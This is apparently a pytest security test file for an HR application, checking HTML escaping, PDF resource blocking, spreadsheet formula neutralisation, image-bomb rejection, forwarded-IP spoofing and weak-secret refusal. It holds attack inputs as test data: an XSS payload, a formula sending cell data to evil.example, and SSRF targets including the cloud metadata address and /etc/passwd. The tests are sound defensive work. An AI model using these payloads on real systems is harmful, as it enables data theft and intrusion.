"""Go-live Stage 3, area B: files, input handling, exports, HTTP and secrets.

Each test is an attack that used to work (or a guard that must keep holding):
  - a name with HTML in a letter: script in HR's browser and files / URLs pulled into the PDF
  - a value starting with "=" in an Excel or CSV export: a live formula in HR's Excel
  - a made-up X-Forwarded-For: a fresh rate-limit bucket (login brute force) and a fake IP in the audit log
  - a short or placeholder SECRET_KEY on a real company's server

    pytest tests/test_security_files_exports.py -q
"""
import csv
import io
import os
import tempfile
from datetime import date

import pytest

os.environ.setdefault("DATABASE_URL", "sqlite://")
os.environ.setdefault("SECRET_KEY", "unit-test")

from openpyxl import load_workbook  # noqa: E402
from pydantic import ValidationError
from starlette.requests import Request

from app.core import config, rate_limit
from app.services import audit_service, document_service, excel
from app.services import report_builder as rb

pytestmark = pytest.mark.unit

XSS = '<img src=x onerror=alert(1)>'
FORMULA = '=HYPERLINK("https://evil.example/?d="&B2,"Open")'


def _letter_context(**over) -> dict:
    ctx = {"currency": "INR", "currency_label": "Rs.",
           "company": {"name": "Acme & Sons", "address": "", "email": "", "phone": "", "website": "", "cin": ""},
           "employee": {"id": 1, "name": XSS, "email": "a@b.c", "department": "Ops", "designation": "<b>Lead</b>",
                        "monthly_salary": 1000, "join_date": "01 June 2026", "phone": "", "employment_type": "Full Time"},
           "manager_name": "M", "manager_designation": "HR", "leave_balance": {}, "today": "17 November 2026",
           "ref_no": "R/1", "message": "<script>steal()</script>", "subject": "Conduct", "note": "", "remarks": "",
           "position": "Lead", "start_date": "", "new_position": "", "effective_date": "", "revised_salary": "1",
           "last_working_day": ""}
    ctx.update(over)
    return ctx


# ─────────────────────────────────────────────────────────────── letters (Jinja + xhtml2pdf)

@pytest.mark.parametrize("doc_type", ["warning_letter", "offer_letter", "experience_letter"])
def test_letter_escapes_html_in_names_and_notes(doc_type):
    html = document_service.render_html(doc_type, _letter_context())
    assert "<img src=x" not in html and "<script>steal" not in html
    assert "&lt;img src=x onerror=alert(1)&gt;" in html          # shown as text, as typed
    assert "Acme &amp; Sons" in html                               # ordinary text still right


def test_pdf_never_reads_local_files_or_fetches_urls():
    cb = document_service._no_external_resources
    for uri in ("http://169.254.169.254/latest/meta-data/", "https://intranet.local/a.png", "file:///etc/passwd",
                "/app/stored_documents/vault/1.png", r"C:\secret.png", "//evil.example/x.css"):
        assert cb(uri, None) == document_service._NOTHING, uri
    assert cb("data:image/png;base64,AAAA", None) is None          # inline images still work

    from PIL import Image
    path = os.path.join(tempfile.mkdtemp(), "someone_elses_photo.png")
    Image.new("RGB", (40, 40), (255, 0, 0)).save(path)
    plain = document_service.html_to_pdf("<html><body><p>Letter</p></body></html>")
    attacked = document_service.html_to_pdf(f'<html><body><p>Letter</p><img src="{path}">'
                                             f'<img src="http://127.0.0.1:9/x.png"></body></html>')
    assert plain.count(b"/Subtype /Image") == 0
    assert attacked.count(b"/Subtype /Image") == 0                 # the local photo is not in the PDF


def test_from_html_caps_the_size():
    from app.routers.documents import HTMLDocRequest
    HTMLDocRequest(html="<p>ok</p>")
    with pytest.raises(ValidationError):
        HTMLDocRequest(html="x" * 1_000_001)


# ─────────────────────────────────────────────────────────────── exports (formula injection)

def test_excel_export_keeps_formulas_as_text():
    book = excel.Book()
    book.sheet("People", ["Name", "=Header"], [[FORMULA, 5], ["Asha", "=1+1"]], note="=note")
    data = book.bytes()
    ws = load_workbook(io.BytesIO(data)).active
    cells = {c.coordinate: c for row in ws.iter_rows() for c in row if c.value is not None}
    assert cells["A1"].value == "=note" and cells["A1"].data_type == "s"
    assert cells["B3"].value == "=Header" and cells["B3"].data_type == "s"
    assert cells["A4"].value == FORMULA and cells["A4"].data_type == "s"
    assert cells["B5"].value == "=1+1" and cells["B5"].data_type == "s"
    assert cells["B4"].value == 5                                   # numbers stay numbers
    import zipfile
    sheet_xml = zipfile.ZipFile(io.BytesIO(data)).read("xl/worksheets/sheet1.xml")
    assert b"<f>" not in sheet_xml                                  # no formula element at all


def test_csv_safe():
    assert excel.csv_safe(FORMULA) == "'" + FORMULA
    for bad in ("+1+1", "-2+3", "@SUM(A1)", "\tcmd", "\rcmd"):
        assert excel.csv_safe(bad).startswith("'")
    assert excel.csv_safe("Asha") == "Asha" and excel.csv_safe(-5) == -5 and excel.csv_safe(None) is None


def test_report_builder_csv_neutralises_formulas():
    cols = [rb.Column("employee_name", "Name", "text"), rb.Column("monthly_salary", "Monthly salary", "number")]
    res = rb.Result(dataset="employees", columns=cols, rows=[[FORMULA, -100.0], ["Asha", 2500.0]], total=2,
                    limit=100, capped=False, masked=[], grouped=False)
    d = {"dataset": "employees", "fields": ["employee_name", "monthly_salary"]}
    content, _, _ = rb.to_file(res, "csv", "People", d, date(2026, 11, 17))
    rows = list(csv.reader(io.StringIO(content.decode("utf-8-sig"))))
    assert rows[1] == ["'" + FORMULA, "-100.0"] and rows[2] == ["Asha", "2500.0"]


# ─────────────────────────────────────────────────────────────── uploads

def test_candidate_face_photo_decompression_bomb_is_refused_before_decoding(monkeypatch):
    """The public pre-boarding link checks a face photo with Pillow: a small PNG that declares
    a huge picture must be refused from its header, not decoded (hundreds of MB per upload)."""
    from PIL import Image

    from app.services import face_model, preboarding
    buf = io.BytesIO()
    Image.new("1", (8000, 8000)).save(buf, "PNG")                 # 64 MP, a few KB on disk
    data = buf.getvalue()
    assert len(data) < preboarding.MAX_FILE
    decoded = []
    monkeypatch.setattr(Image.Image, "convert", lambda *a, **k: decoded.append(1))
    monkeypatch.setattr(face_model, "recognize", lambda *a, **k: pytest.fail("must not reach the face model"))
    out = preboarding.face_check(None, data, "image/png")
    assert out["ok"] is False and "too large" in out["reason"] and not decoded


# ─────────────────────────────────────────────────────────────── client IP (rate limits, audit)

def _request(peer: str, forwarded: str | None = None) -> Request:
    headers = [(b"x-forwarded-for", forwarded.encode())] if forwarded else []
    return Request({"type": "http", "method": "POST", "path": "/api/auth/login", "headers": headers,
                    "client": (peer, 40000), "query_string": b""})


def test_rate_limit_key_ignores_a_made_up_forwarded_for(monkeypatch):
    monkeypatch.setattr(config.settings, "TRUSTED_PROXY_HOPS", 1, raising=False)
    # Through nginx: the caller wrote "1.2.3.4", nginx appended the real address
    assert rate_limit.client_key(_request("172.18.0.5", "1.2.3.4, 203.0.113.9")) == "203.0.113.9"
    assert rate_limit.client_key(_request("172.18.0.5", "5.6.7.8, 203.0.113.9")) == "203.0.113.9"   # same bucket
    assert rate_limit.client_key(_request("172.18.0.5", "203.0.113.9")) == "203.0.113.9"
    assert rate_limit.client_key(_request("172.18.0.5")) == "172.18.0.5"
    # Straight to the backend from a public address: its own address, whatever it says
    assert rate_limit.client_key(_request("8.8.4.4", "1.2.3.4")) == "8.8.4.4"
    # A TLS proxy in front of nginx
    monkeypatch.setattr(config.settings, "TRUSTED_PROXY_HOPS", 2, raising=False)
    assert rate_limit.client_key(_request("172.18.0.5", "1.2.3.4, 203.0.113.9, 10.0.0.2")) == "203.0.113.9"


def test_audit_log_ip_is_not_the_callers_choice(monkeypatch):
    monkeypatch.setattr(config.settings, "TRUSTED_PROXY_HOPS", 1, raising=False)
    assert audit_service._client_ip(_request("172.18.0.5", "6.6.6.6, 203.0.113.9")) == "203.0.113.9"
    assert audit_service._client_ip(None) is None


# ─────────────────────────────────────────────────────────────── secrets

@pytest.mark.parametrize("key", ["unit-test", "your-secret-key-change-this-in-production", "short-but-not-listed",
                                 "e2e-only-secret-not-for-production"])
def test_weak_secret_key_refused_for_a_real_company(key):
    with pytest.raises(ValidationError, match="SECRET_KEY is too weak"):
        config.Settings(_env_file=None, DATABASE_URL="sqlite://", SECRET_KEY=key, DEMO_MODE=False)


def test_strong_secret_key_and_demo_mode_start():
    config.Settings(_env_file=None, DATABASE_URL="sqlite://", SECRET_KEY="k" * 48, DEMO_MODE=False)
    config.Settings(_env_file=None, DATABASE_URL="sqlite://", SECRET_KEY="unit-test", DEMO_MODE=True)   # the demo / tests
